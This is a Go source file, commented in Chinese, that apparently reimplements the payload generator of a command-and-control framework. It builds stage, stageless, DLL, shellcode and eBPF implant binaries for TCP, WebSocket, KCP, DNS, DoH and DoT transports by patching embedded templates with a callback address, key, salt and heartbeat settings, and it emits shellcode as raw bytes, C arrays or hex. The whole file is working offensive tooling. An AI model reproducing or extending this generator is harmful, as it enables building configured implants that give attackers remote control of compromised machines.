package dl

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
)

// Req 描述一次载荷生成请求。字段对应各接口的入参：
//
//	stage / stageless / dll   → 用监听器参数（ConnectAddr / Vkey / Salt / 心跳）
//	listen / listendll        → 用显式参数（Host / Port / Tp / Vkey / Salt）
type Req struct {
	Kind string
	Mode string
	Arch string

	ConnectAddr string // 监听器模式：客户端连接地址 host:port
	Host        string // 显式模式：服务端 IP/域名
	Port        int    // 显式模式：端口
	Vkey        string
	Salt        string
	Proxy       string
	DNSDomain   string // dns/doh/dot 模式：NS 域名（写进 proxy 字段）
	PublicDNS   string // dns/doh/dot 模式：公共 DNS（写进 server 字段）

	DisconnectTimeout int
	PingInterval      int
	Ebpf              bool
	UPX               bool
}

// listenModeDefaults 是 listen / listendll 路径里硬编码的心跳参数（官方行为）。
const (
	listenModeTimeout  = 30
	listenModeInterval = 10
)

// Generate 按官方规则产出载荷，返回内容与下载文件名（<mode>_<arch>）。
func Generate(r Req) (data []byte, filename string, err error) {
	mode := r.Mode
	// listen / listendll 的 tp 原样使用（为空时文件名就是 "_<arch>"），
	// 其它 action 的 mode 来自监听器，空值按 tcp 处理。
	if mode == "" && r.Kind != "listen" && r.Kind != "listendll" {
		mode = "tcp"
	}
	filename = mode + "_" + r.Arch

	// 官方嵌入的 stageless/dll 只有 tcp/ws/kcp/dns/oss(+ebpf_*) 的模板；监听器是
	// doh/dot 时官方是拿 dns 模板生成的（文件名仍写 doh_/dot_），但 listen/listendll
	// 的 tp 原样查表，tp=doh 会得到 file does not exist（第 129 轮实测）。
	assetMode := mode
	if (r.Kind == "stageless" || r.Kind == "dll") && (mode == "doh" || mode == "dot") {
		assetMode = "dns"
	}

	switch r.Kind {
	case "stage", "shellcode":
		return genAddrPort(r, mode, filename)
	case "stageless":
		return genCore("stageless", assetMode, r.Arch, filename, r.listenerConfig(mode))
	case "dll":
		return genCore("dll", assetMode, r.Arch, filename, r.listenerConfig(mode))
	case "listen":
		// ebpf 变体只有 linux 版模板：stageless/ebpf_<tp>_<arch>，且只在 listen 接口生效
		// （listendll 的 ebpf 参数被忽略，仍然下 dll）。
		if r.Ebpf {
			cfg := r.explicitConfig(mode)
			cfg.E = true // ebpf 变体的配置槽里 e=true
			return genCore("stageless", "ebpf_"+mode, r.Arch, filename, cfg)
		}
		return genCore("stageless", mode, r.Arch, filename, r.explicitConfig(mode))
	case "listendll":
		return genCore("dll", mode, r.Arch, filename, r.explicitConfig(mode))
	}
	return nil, "", fmt.Errorf("download: 未知类型 %q", r.Kind)
}

// listenerConfig 组装监听器模式下的 core 配置槽内容。
//
// dns / doh / dot 三个模式的字段映射与其它模式不同（实测）：
//
//	server = PublicDNS（8.8.8.8）      proxy = DNSDomain（d.example.com）
func (r Req) listenerConfig(mode string) CoreConfig {
	server, proxy := r.ConnectAddr, r.Proxy
	switch mode {
	case "dns", "doh", "dot":
		server = r.PublicDNS
		if r.DNSDomain != "" {
			proxy = r.DNSDomain
		}
	}
	return CoreConfig{
		Server: server,
		Type:   mode,
		Vkey:   r.Vkey,
		Proxy:  proxy,
		Salt:   r.Salt,
		L:      false,
		E:      false,
		D:      r.DisconnectTimeout,
		H:      r.PingInterval,
	}
}

// explicitConfig 组装 listen / listendll 模式下的配置槽：L=true 表示"监听模式"，
// 心跳固定 30/10。
func (r Req) explicitConfig(mode string) CoreConfig {
	return CoreConfig{
		// 官方是 host + ":" + port 纯拼接（net.JoinHostPort 会给含冒号的 host 加
		// 方括号，实测 official `host=1.2.3.4:80` → "1.2.3.4:80:9555"）。
		Server: r.Host + ":" + strconv.Itoa(r.Port),
		Type:   mode,
		Vkey:   r.Vkey,
		Salt:   r.Salt,
		L:      true,
		E:      false,
		D:      listenModeTimeout,
		H:      listenModeInterval,
	}
}

// genAddrPort 处理 stage / shellcode：小载荷只改地址与端口，支持 .bin/.c/.raw.txt 三种输出。
func genAddrPort(r Req, mode, filename string) ([]byte, string, error) {
	if mode != "tcp" && mode != "ws" {
		return nil, "", fmt.Errorf("Stage support TCP/WS only")
	}
	// 官方先解析 ConnectAddr（host:port 或 ws://host:port/path），地址不合法就直接
	// 返回 net 的错误文案，根本不会去 embed 里找模板。
	if _, _, err := SplitServer(r.ConnectAddr); err != nil {
		return nil, "", err
	}
	arch := r.Arch
	suffix := ""
	for _, ext := range []string{".c", ".raw.txt"} {
		if strings.HasSuffix(arch, ext) {
			suffix = ext
			arch = strings.TrimSuffix(arch, ext)
			break
		}
	}
	if suffix != "" {
		// .c / .raw.txt 由 .bin 现场生成：先按 .bin 模板打补丁，再套格式
		bin, err := Load(r.Kind, mode, arch+".bin")
		if err != nil {
			return nil, "", err
		}
		if err := patch(bin, r.listenerConfig(mode)); err != nil {
			return nil, "", err
		}
		if suffix == ".c" {
			return FormatC(bin), filename, nil
		}
		return FormatHex(bin), filename, nil
	}

	data, err := Load(r.Kind, mode, arch)
	if err != nil {
		return nil, "", err
	}
	if err := PatchAddrPort(data, r.ConnectAddr); err != nil {
		return nil, "", err
	}
	return data, filename, nil
}

// genCore 处理带配置槽的载荷（stageless / dll / listen / listendll）。
func genCore(kind, mode, arch, filename string, cfg CoreConfig) ([]byte, string, error) {
	data, err := Load(kind, mode, arch)
	if err != nil {
		return nil, "", err
	}
	if err := patch(data, cfg); err != nil {
		return nil, "", err
	}
	return data, filename, nil
}

// patch 是唯一的载荷改写入口：模板里带配置槽就写槽，否则按地址/端口占位替换。
//
// 判据来自 89 份资产的实际扫描结果：
//   - stageless / dll / shellcode(.exe) 每份都有且只有一处 0x5000 个 0x19 填充 → 写槽
//   - stage / shellcode(.bin/.c/.raw.txt) 不含配置槽，只有一组 4 字节地址占位 + 端口占位
func patch(data []byte, cfg CoreConfig) error {
	if HasSlot(data) {
		_, err := PatchCore(data, cfg)
		return err
	}
	return PatchAddrPort(data, cfg.Server)
}

func osReadDir(p string) ([]string, error) {
	ents, err := os.ReadDir(p)
	if err != nil {
		return nil, err
	}
	out := make([]string, 0, len(ents))
	for _, e := range ents {
		if !e.IsDir() {
			out = append(out, e.Name())
		}
	}
	return out, nil
}

func dirJoin(a, b string) string { return filepath.Join(a, b) }

// Specs 返回资产清单（kind → 可用的 mode_arch），供 UI/调试列举。
func Specs() map[string][]string {
	entries, err := osReadDir(Dir)
	if err != nil {
		return nil
	}
	out := map[string][]string{}
	for _, kind := range entries {
		files, err := osReadDir(dirJoin(Dir, kind))
		if err != nil {
			continue
		}
		out[kind] = files
	}
	return out
}
